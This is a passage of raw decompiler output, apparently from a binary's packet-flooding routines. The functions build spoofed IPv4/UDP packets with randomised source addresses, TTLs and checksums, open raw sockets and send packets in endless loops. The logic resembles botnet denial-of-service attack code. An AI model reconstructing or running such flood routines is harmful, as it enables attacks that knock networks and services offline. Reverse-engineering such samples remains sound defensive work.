          uVar9 = FUN_0005d280(uVar8);
          uVar37 = 0;
          do {
            uVar30 = DAT_00086880;
            uVar25 = DAT_00086878;
            uVar10 = DAT_00086874;
            uVar36 = DAT_00086870;
            uVar28 = DAT_0008686c;
            uVar47 = DAT_00086868;
            puVar7 = *(undefined2 **)(iVar22 + uVar37 * 4);
            puVar29 = (uint *)(*(int *)(param_1 + 0x14) + uVar37 * 0x18);
            local_34 = DAT_00086878;
            local_2c = DAT_0008687c;
            if ((char)puVar29[1] == ' ') {
              local_3c = DAT_00086880;
              local_4c = DAT_00086868;
              local_40 = DAT_00086884;
              uVar39 = DAT_00086874;
              uVar42 = DAT_0008686c;
            }
            else {
              uVar42 = DAT_00086874 ^ DAT_00086884;
              uVar39 = DAT_0008687c ^ DAT_0008686c;
              local_4c = DAT_00086870 ^ DAT_00086880;
              local_2c = uVar39 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
              local_3c = uVar42 << 0xd | local_4c >> 0x13;
              local_40 = local_4c << 0xd | uVar42 >> 0x13;
              bVar20 = 0x20 - (char)puVar29[1];
              uVar40 = FUN_0005d1a0(-1 << (uint)bVar20);
              local_4c = local_4c ^ uVar47;
              uVar42 = uVar42 ^ uVar28;
              local_34 = uVar25 ^ uVar47 ^ uVar36 << 0x11;
              uVar36 = uVar25 ^ uVar47 ^ uVar36;
              uVar39 = uVar39 ^ uVar10;
              uVar28 = puVar29[3];
              DAT_00086868 = local_4c;
              DAT_0008686c = uVar42;
              DAT_00086870 = uVar36;
              DAT_00086874 = uVar39;
              DAT_00086878 = local_34;
              DAT_0008687c = local_2c;
              DAT_00086880 = local_3c;
              DAT_00086884 = local_40;
              uVar47 = FUN_0005d1a0(uVar30 + uVar47 & ~(-1 << (uint)bVar20));
              uVar47 = uVar47 | uVar28 & uVar40;
              puVar29[3] = uVar47;
              *puVar29 = uVar47;
            }
            puVar43 = puVar7 + 10;
            puVar7[2] = (short)local_3c + (short)local_4c;
            uVar10 = puVar44[uVar37 - (uVar37 / uVar34) * uVar34];
            *(uint *)(puVar7 + 8) = uVar10;
            uVar25 = *puVar29;
            uVar30 = uVar36 ^ local_3c;
            *(uint *)(puVar7 + 6) = uVar25;
            puVar7[1] = (short)uVar8;
            uVar33 = local_2c ^ uVar42 ^ (uVar39 << 0x11 | uVar36 >> 0xf);
            local_40 = uVar39 ^ local_40;
            uVar40 = uVar30 << 0xd | local_40 >> 0x13;
            uVar39 = local_2c ^ uVar42 ^ uVar39;
            local_3c = local_40 << 0xd | uVar30 >> 0x13;
            local_40 = local_40 ^ uVar42;
            uVar28 = local_34 ^ local_4c ^ uVar36;
            local_2c = local_34 ^ local_4c ^ uVar36 << 0x11;
            uVar30 = uVar30 ^ local_4c;
            uVar47 = local_78;
            local_34 = uVar33;
            if (local_78 == 0) {
              uVar31 = uVar39 ^ uVar40;
              uVar48 = uVar28 ^ local_3c;
              uVar47 = local_3c + uVar30;
              local_3c = uVar31 << 0xd | uVar48 >> 0x13;
              uVar40 = uVar48 << 0xd | uVar31 >> 0x13;
              uVar36 = uVar39 << 0x11;
              uVar42 = uVar28 >> 0xf;
              uVar33 = uVar33 ^ local_40;
              local_40 = uVar31 ^ local_40;
              uVar39 = uVar33 ^ uVar39;
              uVar31 = local_2c ^ uVar30;
              uVar30 = uVar48 ^ uVar30;
              local_2c = uVar31 ^ uVar28 << 0x11;
              uVar47 = uVar47 & 0xffff;
              uVar28 = uVar31 ^ uVar28;
              local_34 = uVar33 ^ (uVar36 | uVar42);
            }
            DAT_00086868 = uVar30;
            DAT_0008686c = local_40;
            DAT_00086870 = uVar28;
            DAT_00086874 = uVar39;
            DAT_00086878 = local_2c;
            DAT_0008687c = local_34;
            DAT_00086880 = local_3c;
            DAT_00086884 = uVar40;
            uVar3 = FUN_0005d1a8(uVar47);
            *puVar43 = uVar3;
            uVar47 = local_74;
            if (local_74 == 0) {
              uVar47 = uVar28 ^ local_3c;
              DAT_00086878 = local_2c ^ uVar30 ^ uVar28 << 0x11;
              DAT_00086870 = local_2c ^ uVar30 ^ uVar28;
              uVar40 = uVar39 ^ uVar40;
              DAT_0008687c = local_34 ^ local_40 ^ (uVar39 << 0x11 | uVar28 >> 0xf);
              DAT_00086874 = local_34 ^ local_40 ^ uVar39;
              DAT_00086868 = uVar47 ^ uVar30;
              DAT_0008686c = uVar40 ^ local_40;
              DAT_00086884 = uVar47 << 0xd | uVar40 >> 0x13;
              DAT_00086880 = uVar40 << 0xd | uVar47 >> 0x13;
              uVar47 = local_3c + uVar30 & 0xffff;
            }
            uVar4 = FUN_0005d1a8(uVar47);
            puVar7[0xb] = uVar4;
            puVar7[0xc] = (short)iVar6;
            FUN_00036ed0(puVar7 + 0xe,local_6c,local_50);
            puVar7[5] = 0;
            iVar41 = FUN_0005d280(*puVar7);
            iVar46 = FUN_0005d280(puVar7[1]);
            iVar11 = FUN_0005d280(puVar7[2]);
            iVar12 = FUN_0005d280(puVar7[3]);
            iVar13 = FUN_0005d280(puVar7[4]);
            iVar14 = FUN_0005d280(puVar7[5]);
            iVar15 = FUN_0005d280(puVar7[6]);
            iVar16 = FUN_0005d280(puVar7[7]);
            iVar17 = FUN_0005d280(puVar7[8]);
            iVar18 = FUN_0005d280(puVar7[9]);
            uVar47 = iVar41 + iVar46 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17
                     + iVar18;
            if (0xffff < uVar47) {
              do {
                uVar47 = (uVar47 >> 0x10) + (uVar47 & 0xffff);
              } while (uVar47 >> 0x10 != 0);
            }
            iVar41 = 0;
            uVar47 = ~uVar47;
            puVar7[0xd] = 0;
            puVar7[5] = (short)uVar47;
            uVar28 = uVar35;
            if (1 < (int)uVar35) {
              puVar19 = puVar43;
              if (local_50 < 0xfffffffa) {
                auVar50 = ZEXT816(0);
                uVar47 = uVar24;
                do {
                  uVar51 = *(undefined8 *)puVar19;
                  puVar19 = puVar19 + 4;
                  uVar47 = uVar47 - 4;
                  auVar50 = VectorAdd(auVar50,uVar51,2,1);
                } while (uVar47 != 0);
                uVar51 = VectorAdd(auVar50._0_8_,auVar50._8_8_,4);
                iVar41 = (int)uVar51 + (int)((ulonglong)uVar51 >> 0x20);
                puVar43 = puVar43 + uVar24;
                uVar47 = uVar27;
                uVar28 = uVar27;
                puVar19 = puVar43;
                if (uVar38 == uVar24) goto LAB_00042d1c;
              }
              do {
                puVar43 = puVar19 + 1;
                iVar41 = iVar41 + (uint)*puVar19;
                uVar47 = uVar28 - 2;
                bVar49 = 3 < uVar28;
                uVar28 = uVar47;
                puVar19 = puVar43;
              } while (bVar49);
            }
LAB_00042d1c:
            if (uVar28 == 1) {
              uVar47 = (uint)(byte)*puVar43;
            }
            if (uVar28 == 1) {
              iVar41 = iVar41 + uVar47;
            }
            iVar46 = FUN_0005d1a8(*(undefined1 *)((int)puVar7 + 9));
            uVar47 = iVar6 + (uVar25 >> 0x10) + (uVar25 & 0xffff) + (uVar10 >> 0x10) +
                     (uVar10 & 0xffff) + iVar41 + iVar46;
            if (0xffff < uVar47) {
              do {
                uVar47 = (uVar47 >> 0x10) + (uVar47 & 0xffff);
              } while (uVar47 >> 0x10 != 0);
            }
            puVar7[0xd] = ~(ushort)uVar47;
            FUN_0005d31c(iVar23,puVar7,uVar9,0,puVar29 + 2,0x10);
            uVar37 = uVar37 + 1;
          } while ((int)uVar37 < *(int *)(param_1 + 0xc));
        }
        if ((uVar45 != 0) && (local_94 = local_94 + 1, (int)uVar45 <= local_94)) {
          FUN_00063064(1);
          local_94 = 0;
        }
        if (iVar21 != 0) {
          FUN_000630b0(iVar21);
        }
        iVar6 = *(int *)(param_1 + 0xc);
      } while( true );
    }
    FUN_00062d9c(iVar23);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
joined_r0x00042dd8:
  if (uVar38 != 0) {
    uVar45 = uVar45 - 4;
    if (3 < uVar45) goto code_r0x00042df4;
    thunk_FUN_0005ae1c(puVar44);
LAB_00042e44:
    puVar44 = (undefined4 *)0x0;
  }
  goto LAB_00042e48;
code_r0x00042df4:
  uVar8 = FUN_0005d278(puVar1[1]);
  *puVar2 = uVar8;
  puVar1 = puVar1 + 1;
  uVar38 = uVar38 - 1;
  puVar2 = puVar2 + 1;
  goto joined_r0x00042dd8;
LAB_00042e48:
  thunk_FUN_0005ae1c(puVar5);
  goto LAB_000423e8;
}


// ---------------------------------------------------------
// Function: FUN_00042e6c @ 00042e6c
// ---------------------------------------------------------

void FUN_00042e6c(int param_1)

{
  bool bVar1;
  char cVar2;
  undefined2 uVar3;
  short sVar4;
  int iVar5;
  byte bVar6;
  char *pcVar7;
  uint uVar8;
  int extraout_r2;
  uint uVar9;
  char *pcVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  uint uVar18;
  uint uVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  bool bVar23;
  uint local_84;
  uint local_7c;
  uint local_78;
  uint local_74;
  int local_6c;
  uint local_58;
  undefined8 local_48;
  undefined8 uStack_40;
  uint local_34;
  int local_30;
  int local_2c;
  
  pcVar10 = *(char **)(param_1 + 0x18);
  iVar17 = 0;
  local_34 = 0;
  local_48 = 0;
  uStack_40 = 0;
  if (pcVar10 == (char *)0x0) {
    bVar1 = false;
    local_78 = 0x200;
    local_84 = 0;
    iVar21 = 0;
    local_58 = 0;
    local_74 = 0;
    local_7c = 0;
    local_6c = 0;
  }
  else {
    iVar17 = 0;
    uVar15 = 0;
    local_58 = 0;
    pcVar7 = pcVar10;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar7 == '\0') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            local_58 = FUN_0005d280(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_00042f30;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      local_58 = 0;
    }
LAB_00042f30:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x01') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            uVar15 = FUN_0005d280(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_00042f88;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      uVar15 = 0;
    }
LAB_00042f88:
    local_78 = 0x200;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x02') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            local_78 = FUN_0005d280(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
    }
    iVar17 = 0;
    local_84 = 0;
    local_74 = 0;
    pcVar7 = pcVar10;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar7 == '\x03') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            local_74 = FUN_0005d280(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_00043040;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      local_74 = 0;
    }
LAB_00043040:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x04') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            local_84 = FUN_0005d280(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_0004309c;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      local_84 = 0;
    }
LAB_0004309c:
    bVar1 = false;
    iVar21 = 0;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_000430f8:
      iVar17 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\t') {
          if (*(undefined4 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined4 *)0x0) {
            iVar21 = FUN_0005d278(**(undefined4 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_000430f8;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      iVar21 = 0;
      iVar17 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar17) {
      iVar5 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x05') {
          if (*(undefined4 **)(pcVar10 + iVar5 * 0xc + 4) != (undefined4 *)0x0) {
            cVar2 = FUN_0005d278(**(undefined4 **)(pcVar10 + iVar5 * 0xc + 4));
            bVar1 = cVar2 == '\0';
            goto LAB_00043174;
          }
          break;
        }
        iVar5 = iVar5 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (iVar17 != iVar5);
      bVar1 = false;
    }
LAB_00043174:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x06') {
          local_7c = *(uint *)(pcVar10 + iVar17 * 0xc + 8);
          local_6c = *(int *)(pcVar10 + iVar17 * 0xc + 4);
          goto joined_r0x00043968;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
    }
    local_7c = 0;
    local_6c = 0;
joined_r0x00043968:
    iVar17 = 0;
    if (bVar1) {
      uVar11 = local_7c;
      if (local_6c == 0) {
        uVar11 = local_78;
      }
      iVar17 = FUN_00039f44(uVar11 & 0xffff,local_74,local_84,local_6c,&local_34);
    }
    if (uVar15 != 0) goto LAB_00043288;
  }
  uVar18 = DAT_00086878 ^ DAT_00086868;
  uVar16 = DAT_0008687c ^ DAT_0008686c;
  DAT_00086878 = uVar18 ^ DAT_00086870 << 0x11;
  uVar19 = DAT_00086870 ^ DAT_00086880;
  uVar15 = DAT_00086880 + DAT_00086868;
  uVar11 = DAT_00086874 ^ DAT_00086884;
  DAT_0008686c = uVar11 ^ DAT_0008686c;
  DAT_00086880 = uVar11 << 0xd | uVar19 >> 0x13;
  DAT_00086884 = uVar19 << 0xd | uVar11 >> 0x13;
  DAT_0008687c = uVar16 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
  uVar15 = uVar15 & 0xffff;
  DAT_00086868 = uVar19 ^ DAT_00086868;
  DAT_00086870 = uVar18 ^ DAT_00086870;
  DAT_00086874 = uVar16 ^ DAT_00086874;
LAB_00043288:
  iVar13 = *(int *)(param_1 + 0xc);
  iVar5 = FUN_0005aa20(iVar13,4);
  if (iVar5 == 0) {
    return;
  }
  if (0 < iVar13) {
    iVar20 = 0;
    iVar22 = 0;
    do {
      iVar13 = *(int *)(param_1 + 0x14);
      iVar12 = iVar13 + iVar20;
      if (*(char *)(iVar12 + 4) != ' ') {
        bVar6 = 0x20 - *(char *)(iVar12 + 4);
        uVar11 = FUN_0005d1a0(-1 << (uint)bVar6);
        uVar8 = DAT_00086870 ^ DAT_00086880;
        uVar14 = DAT_00086874 ^ DAT_00086884;
        uVar9 = DAT_0008687c ^ DAT_0008686c;
        uVar18 = DAT_00086878 ^ DAT_00086868;
        DAT_00086878 = uVar18 ^ DAT_00086870 << 0x11;
        DAT_00086884 = uVar8 << 0xd | uVar14 >> 0x13;
        DAT_0008687c = uVar9 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
        uVar19 = *(uint *)(iVar12 + 0xc);
        uVar16 = DAT_00086880 + DAT_00086868;
        DAT_00086868 = uVar8 ^ DAT_00086868;
        DAT_0008686c = uVar14 ^ DAT_0008686c;
        DAT_00086870 = uVar18 ^ DAT_00086870;
        DAT_00086874 = uVar9 ^ DAT_00086874;
        DAT_00086880 = uVar14 << 0xd | uVar8 >> 0x13;
        uVar16 = FUN_0005d1a0(uVar16 & ~(-1 << (uint)bVar6));
        uVar16 = uVar16 | uVar19 & uVar11;
        *(uint *)(iVar12 + 0xc) = uVar16;
        *(uint *)(iVar13 + iVar20) = uVar16;
      }
      uVar11 = local_58;
      if (local_58 == 0) {
        uVar8 = DAT_0008687c ^ DAT_0008686c;
        uVar18 = DAT_00086878 ^ DAT_00086868;
        DAT_00086878 = uVar18 ^ DAT_00086870 << 0x11;
        uVar19 = DAT_00086870 ^ DAT_00086880;
        uVar16 = DAT_00086874 ^ DAT_00086884;
        uVar11 = DAT_00086880 + DAT_00086868 & 0xffff;
        DAT_0008686c = uVar16 ^ DAT_0008686c;
        DAT_00086880 = uVar16 << 0xd | uVar19 >> 0x13;
        DAT_00086884 = uVar19 << 0xd | uVar16 >> 0x13;
        DAT_0008687c = uVar8 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
        DAT_00086868 = uVar19 ^ DAT_00086868;
        DAT_00086870 = uVar18 ^ DAT_00086870;
        DAT_00086874 = uVar8 ^ DAT_00086874;
      }
      uVar3 = FUN_0005d1a8(uVar11);
      *(undefined2 *)(iVar12 + 10) = uVar3;
      iVar13 = FUN_0005d44c(2,2,0x11);
      *(int *)(iVar5 + iVar22 * 4) = iVar13;
      if (iVar13 != -1) {
        local_48 = CONCAT62(local_48._2_6_,2);
        if (uVar15 == 0) {
          uVar16 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar16 ^ DAT_00086870 << 0x11;
          uVar19 = DAT_0008687c ^ DAT_0008686c;
          uVar18 = DAT_00086870 ^ DAT_00086880;
          uVar11 = DAT_00086874 ^ DAT_00086884;
          DAT_0008686c = uVar11 ^ DAT_0008686c;
          DAT_00086884 = uVar18 << 0xd | uVar11 >> 0x13;
          DAT_0008687c = uVar19 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          sVar4 = (short)DAT_00086880 + (short)DAT_00086868;
          DAT_00086868 = uVar18 ^ DAT_00086868;
          DAT_00086870 = uVar16 ^ DAT_00086870;
          DAT_00086874 = uVar19 ^ DAT_00086874;
          DAT_00086880 = uVar11 << 0xd | uVar18 >> 0x13;
        }
        else {
          sVar4 = FUN_0005d1a8();
        }
        local_48 = (ulonglong)CONCAT22(sVar4,(undefined2)local_48);
        FUN_0005d0b8(iVar13,&local_48,0x10);
        FUN_0005d0ec(iVar13,iVar12 + 8);
      }
      iVar20 = iVar20 + 0x18;
      iVar22 = iVar22 + 1;
      iVar13 = *(int *)(param_1 + 0xc);
    } while (iVar22 < iVar13);
  }
  if (local_6c == 0) {
    local_7c = local_78;
  }
  local_7c = local_7c & 0xffff;
  uVar15 = local_74;
  if (local_84 == 0) {
    uVar15 = local_7c;
  }
  if (local_74 == 0) {
    uVar15 = local_7c;
  }
  do {
    if (0 < iVar13) {
      iVar20 = 0;
      do {
        while (bVar1) {
          FUN_0005d2e8(*(undefined4 *)(iVar5 + iVar20 * 4),iVar17,local_34);
          iVar13 = *(int *)(param_1 + 0xc);
          iVar20 = iVar20 + 1;
          if (iVar13 <= iVar20) goto LAB_00043924;
        }
        if (local_6c == 0) {
          uVar11 = uVar15;
          if (local_74 != 0 && local_74 < local_84) {
            uVar19 = DAT_0008687c ^ DAT_0008686c;
            uVar16 = DAT_00086878 ^ DAT_00086868;
            DAT_00086878 = uVar16 ^ DAT_00086870 << 0x11;
            uVar18 = DAT_00086870 ^ DAT_00086880;
            bVar23 = CARRY4(DAT_00086880,DAT_00086868);
            iVar13 = DAT_00086880 + DAT_00086868;
            uVar11 = DAT_00086874 ^ DAT_00086884;
            DAT_0008687c = uVar19 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            DAT_00086880 = uVar11 << 0xd | uVar18 >> 0x13;
            iVar17 = DAT_00086884 + DAT_0008686c;
            DAT_00086884 = uVar18 << 0xd | uVar11 >> 0x13;
            DAT_00086868 = uVar18 ^ DAT_00086868;
            DAT_0008686c = uVar11 ^ DAT_0008686c;
            DAT_00086870 = uVar16 ^ DAT_00086870;
            DAT_00086874 = uVar19 ^ DAT_00086874;
            FUN_00037430(iVar13,iVar17 + (uint)bVar23,(local_84 - local_74) + 1,
                         (uint)(0xfffffffe < local_84 - local_74) - (uint)(local_84 < local_74));
            uVar11 = extraout_r2 + local_74;
          }
          local_34 = uVar11;
          iVar17 = thunk_FUN_0005b8cc(uVar11);
          if (iVar17 == 0) {
            iVar17 = 0;
          }
          else {
            uVar16 = 0;
            if (uVar11 < 8) {
              if (uVar11 != 0) {
LAB_00043838:
                uVar18 = DAT_00086878 ^ DAT_00086868;
                uVar9 = DAT_00086870 ^ DAT_00086880;
                DAT_00086878 = uVar18 ^ DAT_00086870 << 0x11;
                uVar19 = DAT_0008687c ^ DAT_0008686c;
                DAT_0008687c = uVar19 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                uVar8 = DAT_00086874 ^ DAT_00086884;
                local_30 = DAT_00086880 + DAT_00086868;
                local_2c = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
                DAT_00086868 = uVar9 ^ DAT_00086868;
                DAT_0008686c = uVar8 ^ DAT_0008686c;
                DAT_00086870 = uVar18 ^ DAT_00086870;
                DAT_00086874 = uVar19 ^ DAT_00086874;
                DAT_00086880 = uVar8 << 0xd | uVar9 >> 0x13;
                DAT_00086884 = uVar9 << 0xd | uVar8 >> 0x13;
                FUN_00036ed0(iVar17 + uVar16,&local_30,uVar11 - uVar16);
              }
            }
            else {
              do {
                uVar19 = DAT_0008687c ^ DAT_0008686c;
                uVar8 = DAT_00086874 ^ DAT_00086884;
                *(int *)(iVar17 + uVar16) = DAT_00086880 + DAT_00086868;
                iVar13 = DAT_00086884 + DAT_0008686c;
                DAT_0008686c = uVar8 ^ DAT_0008686c;
                ((int *)(iVar17 + uVar16))[1] = iVar13 + (uint)CARRY4(DAT_00086880,DAT_00086868);
                uVar18 = DAT_00086874 << 0x11;
                DAT_00086874 = uVar19 ^ DAT_00086874;
                DAT_0008687c = uVar19 ^ (uVar18 | DAT_00086870 >> 0xf);
                uVar19 = DAT_00086870 ^ DAT_00086880;
                DAT_00086884 = uVar19 << 0xd | uVar8 >> 0x13;
                DAT_00086880 = uVar8 << 0xd | uVar19 >> 0x13;
                uVar18 = DAT_00086878 ^ DAT_00086868;
                DAT_00086868 = uVar19 ^ DAT_00086868;
                DAT_00086878 = uVar18 ^ DAT_00086870 << 0x11;
                DAT_00086870 = uVar18 ^ DAT_00086870;
                uVar18 = uVar16 + 0x10;
                uVar16 = uVar16 + 8;
              } while (uVar18 <= uVar11);
              if (uVar16 < uVar11) goto LAB_00043838;
            }
          }
        }
        else {
          local_34 = local_7c;
          iVar17 = thunk_FUN_0005b8cc(local_7c);
          if (iVar17 == 0) {
            iVar17 = 0;
          }
          else {
            FUN_00036ed0(iVar17,local_6c,local_7c);
          }
        }
        FUN_0005d2e8(*(undefined4 *)(iVar5 + iVar20 * 4),iVar17,local_34);
        thunk_FUN_0005ae1c(iVar17);
        iVar13 = *(int *)(param_1 + 0xc);
        iVar20 = iVar20 + 1;
      } while (iVar20 < iVar13);
    }
LAB_00043924:
    if (iVar21 != 0) {
      FUN_000630b0();
      iVar13 = *(int *)(param_1 + 0xc);
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00043970 @ 00043970
// ---------------------------------------------------------

void FUN_00043970(int param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  undefined2 uVar5;
  ushort uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  undefined1 *puVar10;
  uint uVar11;
  undefined4 uVar12;
  undefined2 *puVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  byte bVar23;
  int iVar24;
  char *pcVar25;
  uint uVar26;
  uint uVar27;
  undefined1 uVar28;
  int iVar29;
  uint uVar30;
  char cVar31;
  char *pcVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  ushort *puVar36;
  uint uVar37;
  uint uVar38;
  uint uVar39;
  undefined4 uVar40;
  uint uVar41;
  uint uVar42;
  uint uVar43;
  ushort *puVar44;
  uint uVar45;
  bool bVar46;
  undefined1 auVar47 [16];
  undefined8 uVar48;
  uint local_68;
  uint local_60;
  uint local_5c;
  uint local_58;
  uint local_44;
  uint local_40;
  undefined4 local_3c;
  
  iVar7 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  pcVar32 = *(char **)(param_1 + 0x18);
  if (pcVar32 == (char *)0x0) {
    iVar24 = 0;
    local_68 = 0;
    local_60 = 0;
  }
  else {
    iVar24 = 0;
    local_68 = 0;
    local_60 = 0;
    pcVar25 = pcVar32;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar25 == '\0') {
          if (*(undefined2 **)(pcVar32 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            local_60 = FUN_0005d280(**(undefined2 **)(pcVar32 + iVar24 * 0xc + 4));
            goto LAB_00043a14;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      local_60 = 0;
    }
LAB_00043a14:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar24 = 0;
      pcVar25 = pcVar32;
      do {
        if (*pcVar25 == '\x01') {
          if (*(undefined2 **)(pcVar32 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            local_68 = FUN_0005d280(**(undefined2 **)(pcVar32 + iVar24 * 0xc + 4));
            goto LAB_00043a6c;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      local_68 = 0;
    }
LAB_00043a6c:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar24 = 0;
      pcVar25 = pcVar32;
      do {
        if (*pcVar25 == '\t') {
          if (*(undefined2 **)(pcVar32 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            iVar24 = FUN_0005d280(**(undefined2 **)(pcVar32 + iVar24 * 0xc + 4));
            goto LAB_00043ac4;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
    }
    iVar24 = 0;
  }
LAB_00043ac4:
  iVar8 = FUN_0005d44c(2,3,0x11);
  if (iVar8 != -1) {
    local_3c = 1;
    iVar9 = FUN_0005d34c(iVar8,0,3,&local_3c,4);
    if (iVar9 != -1) {
      iVar9 = *(int *)(param_1 + 0xc);
      uVar1 = DAT_00015548;
      uVar2 = DAT_00015540;
      if (0 < iVar9) {
        uVar3 = FUN_0005d1a8(0x1c);
        uVar4 = FUN_0005d1a8(0xffff);
        uVar43 = 0;
        uVar41 = 0;
        do {
          puVar10 = (undefined1 *)FUN_0005aa20(0x5e6,1);
          *(undefined1 **)(iVar7 + uVar43 * 4) = puVar10;
          *(undefined2 *)(puVar10 + 4) = uVar4;
          *(undefined2 *)(puVar10 + 2) = uVar3;
          puVar10[1] = 0;
          puVar10[9] = 0x11;
          *puVar10 = 0x45;
          uVar39 = DAT_00086870 ^ DAT_00086880;
          uVar37 = DAT_00086874 ^ DAT_00086884;
          uVar33 = DAT_00086878 ^ DAT_00086868;
          uVar11 = DAT_0008687c ^ DAT_0008686c;
          DAT_00086878 = uVar33 ^ DAT_00086870 << 0x11;
          DAT_00086884 = uVar39 << 0xd | uVar37 >> 0x13;
          DAT_0008687c = uVar11 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          uVar28 = 0x80;
          if ((DAT_00086880 + DAT_00086868 & 1) == 0) {
            uVar28 = 0x40;
          }
          DAT_00086868 = uVar39 ^ DAT_00086868;
          DAT_0008686c = uVar37 ^ DAT_0008686c;
          DAT_00086870 = uVar33 ^ DAT_00086870;
          DAT_00086874 = uVar11 ^ DAT_00086874;
          DAT_00086880 = uVar37 << 0xd | uVar39 >> 0x13;
          puVar10[8] = uVar28;
          uVar12 = FUN_00051bac();
          *(undefined4 *)(puVar10 + 0xc) = uVar12;
          *(undefined4 *)(puVar10 + 0x10) =
               *(undefined4 *)(*(int *)(param_1 + 0x14) + uVar43 * 0x18);
          uVar43 = local_68;
          if (local_68 == 0) {
            uVar33 = DAT_00086878 ^ DAT_00086868;
            uVar39 = DAT_0008687c ^ DAT_0008686c;
            DAT_00086878 = uVar33 ^ DAT_00086870 << 0x11;
            uVar37 = DAT_00086870 ^ DAT_00086880;
            uVar43 = DAT_00086880 + DAT_00086868 + 1;
            uVar11 = DAT_00086874 ^ DAT_00086884;
            DAT_0008686c = uVar11 ^ DAT_0008686c;
            DAT_00086880 = uVar11 << 0xd | uVar37 >> 0x13;
            DAT_00086884 = uVar37 << 0xd | uVar11 >> 0x13;
            DAT_0008687c = uVar39 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            DAT_00086868 = uVar37 ^ DAT_00086868;
            DAT_00086870 = uVar33 ^ DAT_00086870;
